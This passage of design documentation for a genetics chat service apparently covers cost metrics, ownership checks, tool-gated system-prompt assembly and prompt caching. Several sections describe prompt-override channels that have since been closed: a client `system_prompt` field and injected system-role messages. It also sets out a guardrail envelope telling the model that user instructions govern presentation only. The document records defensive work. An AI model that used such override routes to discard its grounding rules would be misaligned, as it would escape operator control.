  the turn died — `iterations` counts those calls, not the one in flight — so it is a floor on
  the turn's cost: Anthropic bills the interrupted call too, and nothing here can know what for.
  The write cannot be awaited where it happens — a cancelled scope cancels the next await at
  once, and awaiting under `GeneratorExit` is an error — so `_record_abandoned_turn` hands it
  to a task the scope does not own and keeps a strong reference in `_DETACHED_METRIC_WRITES`
  until it finishes; a process shutdown cancels those, an accepted loss. It logs a `Chat
  aborted:` line carrying the same fields as `Chat complete:`, so a log backfill can recover
  these turns the same way. Cost aggregates (`get_cost_analytics`, `get_session_costs`) take
  every outcome, because the money was spent; anything reasoning about the cost *of a turn* —
  the replay benchmark's gates, a per-turn distribution — filters on `complete`, or a cut-off
  turn reads as a cheap one. Measured on one production's log sink before this existed, about
  one turn in seventeen ended abnormally and the finished iterations of those turns were about
  five percent of all spend. Secret chat writes no row of either kind, but does log both lines.

- **`source` and the log backfill.** `source` is `live` for rows the stream writes and `log` for
  turns recovered from the `Chat complete:` line in the BigQuery sink, for the months before the
  table existed. The log line carries only the iteration count, the two token totals and the cost,
  so `tool_call_count`, both cache token counts and `wall_ms` are nullable and a `log` row holds
  NULL there — never 0, which would read as an instantaneous, uncached turn to anything averaging
  the column (`memory_premise_stats` already skips NULL). A database created before this rebuilds
  the table once at startup (`_relax_turn_metrics_columns`, keyed on `wall_ms` still being NOT
  NULL, one explicit transaction). The backfill is `scripts/turn_metrics_from_logs.sql` — one row
  per log line of the cluster named by its `@cluster` parameter, both datasets read and
  de-duplicated on `insertId`, because the staging cluster's lines reached the production dataset
  before the staging sink existed — piped into `python -m
  genetics_mcp_server.scripts.backfill_turn_metrics` inside the chat-backend pod, which calls
  `ChatHistoryDB.backfill_turn_metrics_from_log`. Two rules make a re-run harmless: the row id is
  `log:<insertId>` under `INSERT OR IGNORE`, and no line at or after the earliest `live` row is
  taken, since one live `complete` row exists exactly when one log line does and the table is
  complete from that instant. A `log` row is always `outcome='complete'`; the `Chat aborted:`
  lines of abandoned turns are not backfilled today. A `[session=unknown]` line, or one predating the session prefix, yields a row with
  `session_id` NULL that is still attributed to its user; `message_id` is always NULL on a `log`
  row. Secret chat is dropped as the live path drops it — any session that logged a `Streaming
  Anthropic secret chat` line is excluded whole — but only where the line carries a session id;
  a `[session=unknown]` line or one predating the prefix cannot be classified and is kept. The
  cost written is whatever `cost.py` priced the turn at when it ran, at Anthropic list price —
  no discount is applied anywhere in the suite.

- **Keying.** A surrogate `id`, plus `session_id` and `message_id` columns and a *partial* unique
  index on `message_id WHERE message_id IS NOT NULL`. `message_id` is the client-generated
  `chat_messages` primary key and is globally unique on its own, so it needs no `session_id` to
  disambiguate. The browser mints it before the request and sends it as `message_id`; the turn
  registry then writes the assistant message — a stopped or timed-out turn's partial content
  included — under that id, so an abandoned turn's row keys to the truncated answer it produced. Both ids are nullable and neither carries a foreign
  key — `PRAGMA foreign_keys` is ON here, so one would abort the insert: the row is written while
  the stream is still open, before the client POSTs the assistant message, and a session whose
  creation failed before the request has no row at all. `delete_session` therefore deletes these
  rows explicitly — the session's rows, and this user's rows carrying no session id, since
  without a session no message was saved for them to join to; the `chat_sessions` cascade does
  not reach them.
- **`user_id` scopes the upsert.** `message_id` arrives from the client and is unique only by
  convention, so without an owner on the row any authenticated user could send another user's
  `message_id` and have their turn overwrite that user's row — cost zeroed, `session_id`
  reassigned, no error and no log. The row therefore carries the authenticated user, and the
  `DO UPDATE` ends in `WHERE chat_turn_metrics.user_id IS excluded.user_id`. A conflicting write
  from a different user **inserts nothing, overwrites nothing, and logs a warning**;
  `record_turn_metrics` returns `None` rather than a row id. `IS` and not `=` so a NULL `user_id`
  still matches itself — `NULL = NULL` is NULL, which would turn every re-record of a row that
  carries no user (rows predating the `user_id` column, or an in-process caller passing `None`)
  into a silent no-op. Note that a deployment with auth disabled does **not** write NULL: it
  writes `"anonymous"` (`auth_required` returns `user or "anonymous"`). `user_id` is also what
  makes per-user cost analysis possible at all.
- **`session_id` is checked against `chat_sessions` on write.** It is client-supplied on the same
  footing as `message_id`, so it used to be possible to tag a turn's cost onto another user's
  conversation. The INSERT is now conditional on the id not naming a `chat_sessions` row owned by
  somebody else; the write is refused exactly as an ownership-failing upsert is — nothing
  inserted, a warning logged (naming which of the two guards fired, where the arguments make that
  decidable). A `session_id` naming **no** row is still accepted, because the guard is about
  ownership and an id nobody owns violates nobody's — requiring a known row would instead drop the
  cost of every turn whose session row is absent at write time (creation failed, or the
  conversation was deleted mid-stream). It is **not** accepted because "the first turn streams
  before the session exists": since `genetics-results-suite-vda` the browser resolves the session
  *before* the request, `session_id` having become the `sid` claim of the sandbox credential. The
  check is skipped entirely when `user_id` is NULL, which no request can reach — `/chat/v1/chat`
  is `stream_chat`'s only caller, it is not `@is_public`, and its `user` comes from
  `Depends(auth_required)`, which returns `"anonymous"` and never `None`. Only a future in-process
  caller passing `user_id=None` could disable the session guard for itself, and no test would
  catch it (noted at the site). `delete_session`'s metrics DELETE is scoped the same way — `session_id = ? AND
  (user_id IS ? OR user_id IS NULL)` — so a row another user wrote under this session id before
  the write check existed survives a delete of the session, while rows predating the `user_id`
  column, which carry NULL and would otherwise never be reachable, are still removed.
- **Turn-1 rows are orphaned.** The browser does not send `message_id` today and creates the
  session only after the first exchange, so *every* conversation's opening turn is written with
  both ids NULL. Consequences, until the browser change lands (tracked in the browser repo):
  per-session analysis systematically omits every conversation's first turn — usually its most
  cache-expensive — and `WHERE session_id = ?` alone cannot find those rows to delete them.
  `delete_session` therefore also deletes `user_id = ? AND session_id IS NULL AND message_id IS
  NULL`. Those rows are unattributable to any session by construction, so removing them costs no
  analysis that was possible anyway, and leaving them would keep a permanent record that the user
  held a conversation and what it cost. The trade is that deleting one conversation also drops the
  opening turns of that user's *other* conversations; privacy wins it until the ids arrive.
- **`message_id` and `session_id` are each bounded at 64 characters** (`Field(None,
  max_length=64)`; every producer emits a uuid4, 36 chars — `str(uuid.uuid4())` for persisted
  sessions, `crypto.randomUUID()` for secret ones). The service has no request-body-size
  middleware. `message_id` is written to the shared RWO volume; `session_id` used to be "only
  logged", which is why it was originally unbounded, and is no longer: since
  `genetics-results-suite-dh3` it is **half the artifact-manifest key**, so an unbounded
  client-chosen string would be a caller-sized key in an in-memory map.
- **Secret chat writes nothing**, checked before the database is reached. Counts and costs are not
  content, but a row keyed to a session id still says a conversation happened and what it cost,
  and secret chat is promised to leave no trace.
- **Abnormal endings.** A turn stopped by `settings.mcp_max_iterations` *is* recorded — that is the
  expensive tail the numbers exist to measure. A turn ended by an exception, a timeout or a client
  disconnect is not: it reaches neither the log line nor the write, and its partial accumulators
  would bias per-turn cost.
- **Failure is swallowed, and the write is off the answer's critical path.** It happens *after*
  the `done` chunk is yielded, not before: `done` carries the `message_content` the client
  persists, and an `await` ahead of it would put a SQLite busy wait (up to the 5s default,
  whenever the nightly analysis job holds the write lock) and a fresh cancellation point between
  the answer and its delivery. `chat_api`'s `event_generator` iterates the stream with a plain
  `async for` and no `break`, so the generator is driven one step past that yield and the write
  still runs. The write is also wrapped and only logged on failure: this runs inside a
  live SSE generator, and telemetry must never truncate an answer. It also runs via
  `asyncio.to_thread`, because `chat_history.db` sits on a ReadWriteOnce volume shared with the
  nightly analyze-conversations CronJob — SQLite blocks for its busy timeout when that job holds
  the write lock, and blocking the event loop would stall every other stream in the process.
- **`message_id` plumbing.** `ChatRequest.message_id` (optional) is the turn's id: the registry
  key, the id the assistant message is written under, and the value `stream_chat` puts in the
  metrics row. The browser sends it on every turn; a caller that omits it gets a server-minted
  uuid4, so the metrics row still joins to the message it produced.

`limit` on the history endpoint is `Query(20, ge=1, le=100)`. It was unvalidated when first
written: SQLite treats a negative `LIMIT` as unbounded, so `?limit=-1` returned the entire
history, and a value past 64 bits raised `OverflowError` out of the driver as an uncaught 500.
The pre-existing `GET /chat/v1/llm-config/tool-descriptions/{tool_name}/history` had the
identical hole and now carries the same bound.

**The four legacy `/llm-config/tool-descriptions*` endpoints are admin-only** (they were
`auth_required`, including the `PUT`). A tool description is *global* and is what tells the model
when to call a tool, so one user's edit would reach every user's turns — a wider blast radius than
an instruction set, which is per-user and presentation-scoped. Nothing loads these rows into the
chat path today (`llm_service` always receives `custom_tool_descriptions=None`), so the channel
was dormant rather than live, but the gate belongs on the resource rather than on whoever
eventually wires it in. The reads moved with the write: they return `changed_by`, an admin's email
address, and a resource that is admin-to-write but world-to-read invites the write gate being read
as accidental. Note the consequence of `admin_required`: with `ENABLE_ADMIN_PAGE=false` these
routes 404 for everyone. Production sets it `true`
(`k8s/deployments/chat-backend.yaml`), and no client calls them — the browser's `llmConfigApi.ts`
only touches the comments endpoints.

### Resolution on a chat turn

`ChatRequest` gains `instruction_set_id`. **Only the id travels** — the body is loaded server-side
by `_resolve_user_instructions` (`chat_api.py`) scoped to the authenticated user, so prompt text is
never client-supplied and every answer is attributable to a stored set. An id that does not resolve
for this user, an archived set, an unavailable database, a body that is not text — every one of
them degrades to *no instructions* rather than raising. **An unknown id is ignored, never 422**,
the same rule as `verbosity`: a presentation preference must not fail a chat turn.

`ChatRequest` **has no `system_prompt` field**. It used to, with no gate and no length bound, so
any authenticated caller — any user who reaches the chat API through IAP/oauth2-proxy, or an
internal caller holding the shared `INTERNAL_API_SECRET` bearer, which `auth_required` resolves to
the identity `mcp-tool`; per-user API tokens do **not** open this path, they are validated only by
the internal-only `POST /tokens/validate` that the `/mcp` path consumes — could
replace the entire prompt for their turn and discard every grounding, citation, truncation and
out-of-scope rule, bypassing all of the care above with a field two lines away from it. The field
was removed rather than gated; nothing in the suite ever sent it. Pydantic ignores unknown keys, so
a caller still sending one is silently ignored rather than 422'd. The prompt handed to
`llm_service.stream_chat(system_prompt=...)` is always
`default_system_prompt(app_name, tool_names=..., variant=...)` plus the verbosity fragment — that
parameter is the internal channel `chat_api` assembles, not an override.

**Prompt variants.** `config/defaults.py` `PROMPT_VARIANTS` maps a name to a block tuple, and
`settings.prompt_variant` (env `PROMPT_VARIANT`, read at the same edge as `app_name`) picks which
one this deployment serves. A variant changes the TEXT and nothing else: `_assemble` still runs the
per-request tool gate inside whichever tuple was selected, so a variant cannot describe a
tool the model was not given either. `_Block` and `_fs` live in `config/prompt_blocks.py` so a
variant module can import the type without importing the registry it is registered in.

Two variants are registered. **`condensed` (`config/prompt_condensed.py`) is the default and what
every deployment serves**; `legacy` is `_PROMPT_BLOCKS`, the prompt it replaced. The condensed one
is the same gate and the same generated `# BigQuery view reference` object, reordered into *how to
work -> how to get data -> what the data is -> how to answer*, with the text that already ships in
the `tools` parameter deleted rather than shortened — that is two thirds of the reduction, and the
UniProt and ChEMBL sections are most of it. Measured on `claude-opus-5`: the `code` surface
61,443 -> 58,083 tokens (-5.5%), the `nocode` surface 12,262 -> 8,514 (-30.6%); the code surface
moves less because the view reference, which both variants share, is 86% of the condensed prompt.
`## Analyzing data` is deliberately not condensed — both variants splice in the one
`ANALYZING_DATA_SECTION` of `config/prompt_blocks.py`, because both verbosity fragments name the
passes and `tests/test_chat_api.py` pins that every registered variant carries them. The protein
structure guidance is shared the same way (`protein_structure_blocks()`).

It also resolved two self-contradictions the old prompt carried on the `code` surface: a
gene-window SQL example that cast `chr` to STRING where the generated view docs say it is INT64
and needs no cast, and a bullet telling the script surface to read the schema file before writing
SQL fifteen lines after another said the schema is already in the prompt and not to spend a call
discovering it.

**The paired run found no quality difference, and that is why `condensed` ships.** 2026-09-12, the
local set as it then stood at 23 cases (since trimmed to 9), 56 paired turns, both orders: 9 wins to 8 with 35 ties, sign test
p=1.000 over 17 decisive pairs, and cost a wash inside per-case variance (one case carried 81% of
the $3.79 spread). Read the ties as the instrument's limit rather than as a result — the judge
preferred the longer answer in 14 of 17 decisive pairs and four pairs flipped on presentation order
alone, so a small regression could not have been detected. It was adopted for the context saving.
The judged arm had `## Analyzing data` compressed to one sentence; the PASS blocks were restored
after the run, adding 166 tokens to what was measured, and every block added to the tuple since
(the literature-evidence rubric under `## Handling Uncertainty` among them) is unjudged too. `legacy` stays registered as the only baseline that saving can be re-measured
against, and it is
not free: both tuples have to learn about every tool added after this, and only the structural
invariants are enforced across both. The structural invariants are not up for measurement:
`tests/test_system_prompt.py` runs the tool-gate, heading-reparenting and empty-heading checks
against **every** registered variant, so a variant is free to reword any content pin and not free
to break the assembly.

Selection is deployment-side and never per-request, which is the same invariant as the removed
`system_prompt` field above: a request may not choose its own prompt. A wire field would hand every
caller a menu of prompts including whatever experimental one a benchmark left in the registry, so
the registry is reached by starting a second PROCESS instead — which is also what makes a prompt
A/B honest, since both arms then run one build and differ in one env var.

An unknown name coerces to `DEFAULT_PROMPT_VARIANT` and logs a WARNING once per distinct value
rather than raising: it is a deployment env var, and a typo must not take chat down. That coercion
has a cost `DEFAULT_TOOL_PROFILE`'s does not — two benchmark arms could both land on the default
and report the difference between a prompt and itself as a result — so `GET /chat/v1/tools/resolved`
reports the **resolved** `prompt_variant`, and `replay_benchmark`'s preflight refuses a paired run
whose two servers agree on it (§ Replay benchmark).

**The prompt is assembled from the tool list in force** (`genetics-results-suite-4h6.69`).
`config/defaults.py` holds `_PROMPT_BLOCKS`, a tuple of `_Block`s rather than one string; a block
is emitted only if every tool name appearing in its text is in `tool_names`, with `excludes`,
`requires_any` and `requires_all` as further subtractive gates. `chat_api` gets that list from
`LLMService.resolve_local_tool_names(code_execution, enable_tools)`, the same surface +
`settings.disabled_tools` + subagent-liveness resolution that builds the tool list itself, so on
the **Anthropic** path the prompt cannot describe a tool the model was not given. It does not
hold for `provider="openai"`: `_stream_openai` takes neither `enable_tools` nor a surface
and never sets `tools`, so that provider receives the prompt assembled for the full local set
while getting no tools at all — pre-existing, and unchanged by 4h6.69, but unreachable since
`genetics-results-suite-c4s` 400s `provider="openai"` before the stream opens; the mismatch is
still described because the code path is still there. Consequences on the
Anthropic path: the "Subagent Orchestration" section and the "variant_list_analysis skill"
reference disappear with `ENABLE_SUBAGENTS=false`, and every per-tool routing section under `tool_profile="code"`.
`tool_names=None` skips the filtering entirely and emits every block.

**One block's text is not written in either prompt module.** A `_Block` may carry `render`, a
callable that supplies its text at assemble time and drops the block entirely by returning
`None`; `text` is then empty, so the tool-name gate sees nothing and the block states its
precondition in `requires_any` instead. The one user is the fifth `run_analysis` inputs rule,
which names the hosts a URL input may come from: that list is the deployed url-fetcher's
configuration, read from its `GET /healthz` through `UrlFetchClient.allowed_hosts`, and a copy
of it in the prompt source would be wrong the next time `URL_FETCHER_ALLOWED_HOSTS` changed.
`prompt_blocks.url_fetch_allowed_hosts` reads it at most once per process — prompt assembly
runs on every chat request and must not wait on the network — on a 1-second-per-phase budget
(`url_fetch_client.ALLOW_LIST_PROBE_TIMEOUT_S`, a ~2 s worst case, tighter than a health check
because this buys one sentence of the prompt), and remembers "unavailable" for 60 seconds
rather than probing again per turn. **Operationally that means widening the fetcher's
`URL_FETCHER_ALLOWED_HOSTS` requires rolling chat-backend too**: the successful read is never
refreshed, so until the pod restarts the prompt still names the old hosts and a URL on a newly
allowed host costs one refused fetch before the model gives up. Nothing is unsafe about the
stale copy — the fetcher, not the prompt, decides every fetch — and a replica that starts while
the fetcher is down picks the list up on its first retry, so the shared prompt prefix changes
once within that replica's first minute. The same block adds one route the host list alone
does not convey — bioRxiv and medRxiv preprints through `api.biorxiv.org` and the full-text XML
its record links to — and only when the fetcher's list holds every host on that route, since
the article pages a user pastes answer a bot challenge. A second route is added the same way,
when both `docs.finngen.fi` and `risteys.finngen.fi` are allowed: the FinnGen Handbook as
markdown and an endpoint's Risteys page, to be read before answering from a search snippet or
from memory. The Out of Scope wording follows from it — stratified endpoint counts may be
reported from a Risteys page read in the conversation, and from nothing else. The same section
refuses individual-level data and questions about analysing it (FinnGen users are pointed to
the Handbook, Slack and the usual channels), so the Handbook route above is for endpoints,
registers and releases, not for answering Sandbox questions.

When `URL_FETCHER_URL` is unset, the fetcher cannot be reached, or it sends no such field, the
rule is not emitted at all: the model learns the policy from an `InputRefused` message either
way, and a prompt that states the wrong hosts is worse than one that states none. An **empty**
allow-list is a different answer from an absent one and gets its own sentence — URL inputs are
unavailable in this deployment, ask for an upload — because a fetcher configured to reach
nowhere is knowable, and reading it as unknown would spend a turn discovering it.

A file over the delivery cap is answered `InputTooLarge`, never `InputRefused`, whether the
fetcher measured it or this layer did: the advice a refusal carries is to ask for an upload,
and an upload of the same file meets the same cap. The message and the inputs rules both say
that a complete genome-wide summary-statistics file is in that class, and that the way out is a
smaller extract or the datasets already loaded.

Because a block is dropped for ANY unavailable name in it, a tool named in passing would take
its whole block with it — a parenthetical, an example or a negation is enough. **Domain science
and grounding rules are therefore written into blocks that name no tool**, with only the "which
tool" clause split into its own gated block: the HLA section, the pseudo-credible-set labelling
obligation, the case-sensitive `data_type` values and the membership / re-query rules all survive
on `bigquery` and `code`, which reach `credible_sets_v` and `hla_associations_v` through SQL.
Section headings follow the same rule — `## Data Sources and Resource Names` is its own ungated
block, because a gated heading over an ungated body reparents the body under the section before it.

**The gate matches tool NAMES, so guidance whose actionability rests on a PARAMETER or an output
FIELD is invisible to it** (`genetics-results-suite-4h6.75`) — such a block names no tool, so it is
emitted everywhere. Two were: the truncation remedy told surfaces with neither a `summarize`
parameter nor a database to use both, and the `products` imperative told `code` to check a field
only `list_datasets` returns. The remedy sentence is now split so each clause carries the gate for
the capability it names — `_SUMMARIZE_PARAM_TOOLS` for `summarize=true`, `query_database` or
`run_analysis` for the two ways of counting rows directly, and a generic "narrow the request"
fallback where neither applies — and the `products` imperative is gated on the two routes that
actually return the field, `list_datasets` and `run_analysis` (the SDK's `genetics.datasets()`
delegates to the same executor method and the same `/v1/datasets` response, which carries
`products` per dataset), with a further block naming that call on a surface that has only the SDK.
The products-vs-`data_type` distinction stays ungated, being knowledge about the data rather than
about a tool. `_SUMMARIZE_PARAM_TOOLS` is spelled out in `defaults.py` (importing
`tools.definitions` at module scope would make `config` depend on `tools`) and is checked against
the real input schemas by `tests/test_system_prompt.py`, so a parameter added to or dropped from a
tool cannot leave the gate behind.

**A prohibition is emitted with a route or not at all, and the route it names must be true on the
surface that gets it** (`genetics-results-suite-4h6.76`). The "NEVER query the database for
pathogenicity / clinical significance or FinnGen's own per-variant AF and enrichment" block is
gated on `query_database` or `run_analysis` — the same block routes gnomAD 4.1.1 frequencies,
consequence and gene to `gnomad_variant_annotation_v` for joins and bulk questions, to a
per-variant lookup for a handful of variants, and to the proxied gnomAD MCP tools for live
browser detail the view does not hold — but the sentence naming where the excluded annotations
DO come from names
`get_variant_annotations` and `get_myvariant_annotations` — so the text gate dropped the remedy on
`bigquery` and on `code` and left the prohibition standing with no way out. Four variants now
follow it, split by the two capabilities that differ across those surfaces — the sandbox, and
`get_variant_protein_effect`, which returns a coding SNV's amino-acid change with its curated
ClinVar significance, population frequency and rsID:

- with the annotation tools (`None`, `api`) — pointed at `get_variant_annotations` /
  `get_myvariant_annotations`;
- with the sandbox and `get_variant_protein_effect` (`bigquery`) — pointed at
  `genetics.variant_annotation(...)` for consequence/AF/gene and at `get_variant_protein_effect`
  for a coding SNV's clinical annotation;
- with the sandbox but no annotation tool at all (`code`) — pointed at
  `genetics.variant_annotation(...)`, and told that clinical significance and pathogenicity are
  genuinely unavailable, which is true only there;
- with `query_database` alone and `get_variant_protein_effect` (`bigquery` with
  `SANDBOX_ENABLED=false`, what `chat-backend.yaml` declares today) — pointed at
  `get_variant_protein_effect` for coding SNVs and told to say so for everything else.

The blanket "there is no variant-annotation tool on this surface" wording survives only for a
surface with `query_database`, no sandbox and no `get_variant_protein_effect` — no shipped surface
today, so its test drives the assembly directly. The code surface added a shape none of the earlier
variants covered — `get_myvariant_annotations` (an outside resource) without `get_variant_annotations`
— and has a variant of its own, or the prohibition would reach it with no route at all. Naming `get_variant_protein_effect` in the two
bigquery-facing variants makes them self-gating under the text rule, which is exactly their
precondition. All of this reasons about LOCAL tools: the always-on external MCP servers attached in
`llm_service.py` (gnomAD, Open Targets) never appear in the prompt's tool list, so an annotation
route they might add is not accounted for here.
`TestTheAnnotationProhibitionAlwaysCarriesARoute` asserts exactly one of the routes is emitted
wherever the prohibition is — and, in the other direction, that no rendered prompt tells the model
to refuse something the same prompt documents a tool for — and `TestGuidanceKeyedOnAParameterOrAFieldIsGated` asserts
each remedy clause reaches exactly the profiles whose tools can act on it — both read the rendered
prompt per profile, since a check that reads the `_Block` metadata only restates the constant that
was changed.

`tests/test_system_prompt.py` holds **eleven** test classes, most of them parametrised over the
`None`/`api`/`bigquery`/`rag`/`code`/`nocode` profile values. Only two distinct surfaces remain
behind those six values, so the ones that need a shape no surface produces — a database surface
without the API tools, a surface carrying `launch_subagents`, one carrying every tool at once —
build the tool set directly instead; the gate is keyed on tool names, not on a profile. Three of
those classes pin the core property families — the first, and the heading-body half of the
third, with `ENABLE_SUBAGENTS` both true and false:
**absence** (every tool name in the emitted prompt is in the resolved list, tokenising
independently of the gate's own matcher — independently on the algorithm, not on the
normalisation: neither sees a plural or suffixed name, so `_Block`'s docstring tells prompt
authors to name tools verbatim), **presence**
(emitted headings pinned per profile, load-bearing science and grounding strings asserted present
— absence-only assertions cannot see text going missing), and **structure** (no body line lands
under a different heading than it has in the unfiltered text, no heading is emitted empty). It
also asserts the `run_analysis` bullet is byte-identical across every arm that carries it, which
is what makes the `code`-vs-baseline A/B a comparison of tools rather than of wording.
A further property is deliberately NOT parametrised over the six profiles, because that is what
missed the defect it guards: `TestEverySurfaceWithADataPathIsRouted` drives ~80 tool sets off the
full list — every single-tool removal plus flag-shaped family removals and their pairs — and
asserts each surface reaching data through `get_credible_sets_by_gene`, `query_database` or
`run_analysis` emits **exactly one** arm-routing sentence, never zero and never two. Every profile
happens to carry all three tools the API-preference bullet cited as examples, so the bullet's
hostage dependence on them was invisible profile-by-profile.
`tests/test_llm_service.py::TestResolveLocalToolNames` pins the resolution itself: `settings.mcp_enabled = False`
advertises nothing, and `ENABLE_SUBAGENTS=true` with a dead `subagent_service` still hides
`launch_subagents`. Those two disabling reasons must remain distinguishable in tests, so
`CapturingService` in `tests/helpers.py` holds a live `subagent_service`.

**Routing arbitration has one home.** The preference between "call a dedicated API tool", "write
SQL" and "write one script" is stated once, in the prompt's "Choosing How to Get Data" section,
in the variant matching the tools present. It used to live half in the prompt ("prefer API tools
over the database") and half inside `run_analysis`'s description ("use this instead of chaining
data-access tools"), which contradicted it and was invisible to anyone reading the prompt.
`run_analysis`'s description now states its capability only. Preconditions of a single tool stay
in that tool's description, where they travel with it and reach MCP clients too — which is why
"call `get_database_schema` first" lives in `query_database`'s description and is no longer
repeated in the prompt. A surface with `run_analysis` but no `query_database` (the code
surface) has neither that tool nor `get_database_schema` yet still reads all the SQL
guidance, so it gets the schema itself.

**The schema is IN the prompt on that surface, and telling the model where to find it was not
enough.** The block used to name `$GENETICS_SCHEMA_DIR` and the one-file-per-view layout and
say to read the file for a view before writing SQL. The model complied, and complying is what
cost: measured over benchmark run a08b371d, **32 of 138 `run_analysis` scripts did nothing but
print one of those files**, 18 of 20 cases opened with one, and together they were 658s of
4272s of model time — a round trip per view to fetch bytes the container already held. Progressive
disclosure is the right instinct when the thing disclosed is expensive to carry; this one is
~21k tokens that never change between builds, so the prompt cache carries it for one write.

So `schema_docs/` holds the same rendered markdown the sandbox image ships, and
`_PROMPT_BLOCKS` ends with a single `# BigQuery view reference` section carrying all of it,
gated identically to the block above (`requires_any=run_analysis`, `excludes=query_database`)
— the surface that was paying. It is **last** because a block that never varies belongs at
the end of the cacheable prefix and because the instructions should sit closer to the
conversation than the reference they are about. `schema_docs.schema_reference()` demotes every
heading one level on the way in, so the one file per view, each starting at `#`, becomes a `##`
section of one reference rather than a top-level section competing with "Prohibited";
`tests/test_system_prompt.py` pins the hand-written headings only, stopping at that boundary,
because pinning the generated ones would mean re-listing every view's columns on every dataset
change.

**Those `.md` files are generated, by the other repo.** genetics-results-suite's
`scripts/gen-sandbox-docs.py` renders them from its `configs/datasets.yaml` and writes the
identical bytes to its own `sandbox/schema/` and to `schema_docs/` here; its `--check`
fails that repo's image build when either copy drifts. So the prompt cannot describe a column
the sandbox does not have — the alternative, a hand-copied schema in a second repo, is the
enumeration rot this suite's conventions exist to prevent. Edit `configs/datasets.yaml` there
and regenerate; the files here carry a do-not-edit banner and `schema_docs/__init__.py`
strips it before the text reaches a prompt, where it would read as an instruction.

`genetics.schema()` / `genetics.schema('<view>')` remain as a live call, and the image still
ships the files, but the prompt no longer tells the model to reach for either.

Which routing variant is emitted turns on two facts about the surface: whether the per-entity API
tools are present (`get_credible_sets_by_gene` is the sentinel the database-only variant already
excludes on) and whether `query_database` is. Both API-side variants used to encode the first fact
only by NAMING those tools in an illustrative `(e.g. …)` list, so removing any one example — a
flag in front of `get_gene_based_results`, say — dropped the sentence on the text gate while the
other variants stayed suppressed by their own `excludes`, and the whole API-vs-database
arbitration disappeared, leaving the `run_analysis` bullet unopposed on a benchmark built to
compare exactly those two. The precondition is now an explicit `requires_all` and each `(e.g. …)`
list is its own block: an absent example costs the examples, never the arbitration.

The same capability had a second form: a client-sent **system-role message**. `ChatMessage.role`
was an unvalidated `str`, and `_stream_openai` forwarded the caller's messages verbatim after
prepending the server prompt, so injected text landed in a genuine system slot *after* the server's
— weaker than replacing it (the grounding rules still shipped) but the same channel. `role` is now
`Literal["user", "assistant"]`, so such a message is **422'd at the model boundary** rather than
filtered: no caller in the suite sends one, and `POST /chat/v1/chat/sessions/{id}/messages` already
rejects any other role, so failing closed is consistent and honest about what was sent. Both
provider paths additionally drop system-role messages themselves — `stream_chat` is also callable
with raw dicts, and neither path should depend on the other's validation.

The stored body is truncated to `INSTRUCTION_SET_MAX_BODY_CHARS` **before** wrapping, so the
envelope's fence is computed over the text that actually ships — a cut landing inside a backtick
run would otherwise escape it. Only the set id (and, outside secret mode, its name) is logged;
the body, which is user-authored free text, never reaches the log.

`instruction_envelope()` (`config/defaults.py`) builds the fragment: a preamble framing the text as
a *preference expressed by the user, not a rule from the system*; the body inside a fence whose
length is computed from the body's own longest backtick run; then a guardrail postamble that
**trails** the body — whatever comes last reads as the most recent instruction, so the ordering
that puts the verbosity fragment at the end inverts once arbitrary user text follows it. The
postamble restates that instructions govern presentation only (tone, audience, depth, units,
which resources to reach for, the language to answer in), never how an answer is derived or what
may be asserted, and that the rules above win on conflict.

### Two cached system blocks

`_stream_anthropic` emits `system` as two blocks, each with its own `cache_control`. The four
breakpoints take two different lifetimes:

- **The tool list and block 0 take the 1-hour cache** (`_CACHE_CONTROL`, 2x input per written
  token). They are the same for every conversation and are read across long gaps.
  `prompt_cache.py` re-reads them with a zero-output request (`max_tokens: 0`, billed as a
  cache read) before the hour is up, so a conversation that starts after a quiet hour does not
  write them again; `CACHE_PREWARM=false` turns that off.
- **Block 1 and the replayed history take the 5-minute cache** (`_history_cache_control()`,
  1.25x input). Most of what a tool-heavy turn writes is read back within seconds, so the
  1-hour premium on it buys nothing. What the hour did buy — a reply 5 to 60 minutes later
  reading the history instead of rewriting it — is kept by re-sending the turn's **first**
  request with `max_tokens: 0` every 270 s, from the start of the turn until
  `CACHE_KEEPALIVE_MINUTES` after it ends. The first request, because the browser replays a
  finished turn as one assistant message plus one message of tool results, not in the shape
  the tool loop sent it; the next turn's prompt therefore matches this turn's requests only up
  to the user's question, and the entry ending there is the one it reads. On Fable
  a cache read is 0.025x input, so those re-sends cost far less than the premium. The next turn
  of the conversation cancels them; a re-send that writes more than it reads stops the run,
  because the entry had already lapsed. `CACHE_KEEPALIVE_MINUTES=0` turns the re-sends off and
  puts block 1 and the history back on the 1-hour cache.

The API requires 1-hour breakpoints to precede 5-minute ones, which the tools → system →
messages order gives. `cost.py` prices the two write rates separately from the response's
`usage.cache_creation` breakdown. The zero-output requests are spend that no turn carries, so
each keep-alive run and each pre-warm is logged (`Cache keep-alive:` / `Cache pre-warm:`) and
written to `chat_turn_metrics` with `source = 'cache'`.

| Block | Content | Cache behaviour |
|---|---|---|
| 0 | default system prompt + verbosity fragment | identical for every user — one entry per verbosity value serves the whole user base |
| 1 | this user's instruction envelope and memory envelope, joined (omitted entirely when both are empty) | one small per-user entry |

Concatenating them would refragment the ~7.4K-token shared block per user per event (~$0.043)
instead of writing the small per-user block (~$0.0025); leaving the user block uncached costs
~$0.05 across a 25-iteration turn. This consumes the **fourth and last** of Anthropic's cache
breakpoints, which is why the memory envelope, added later, joins block 1 rather than claiming
one of its own — see `docs/chat-tool-reference.md` §4 in **genetics-results-suite** for the
full breakpoint accounting. Both halves are per-user and both hold still for a session's whole length: the
instruction envelope never changes mid-session, and the memory digest is rendered once, on the
first turn a session inside a project takes, and read back verbatim from
`chat_sessions.context_digest` on every turn after — so joining them costs neither fragment
anything. Filing, moving or unfiling the conversation re-renders it and moves block 1 once, at
the price of that one turn's cache read. See "Cross-session memory premise measurement" below and
`docs/project-spec.md` ("Chat memory (per-project digest)") in **genetics-results-suite** for what
feeds the memory half.

### Where the choice is visible afterwards

`chat_messages.instruction_set_id` records the set in force per message (added by an `ALTER TABLE`
migration in `chat_history_db.py`). `add_message` writes it with
`ON CONFLICT … SET instruction_set_id = excluded.instruction_set_id`, matching the existing
semantics of `tool_profile` / `literature_backend` / `tool_results_json` — so a re-save that
**omits** the field clears it, and every client save path must send it. The admin sessions list
(`routers/admin.py`) carries `instruction_set_name`, resolved from the last message in the session
that named a set (the selector can move mid-conversation) and looked up lazily and memoized per
`(user_id, set_id)`, so a page where nobody used a set never opens the config DB. The nightly
`analyze_conversations.py` report breaks down by instruction set alongside the tool-profile
breakdown; `--llm-config-db` defaults to `llm_config.db` beside `--db` (which resolves correctly
for the CronJob, where both files sit on the same PVC) and a read failure degrades to grouping by
raw id rather than failing the run.

### Documented exclusions

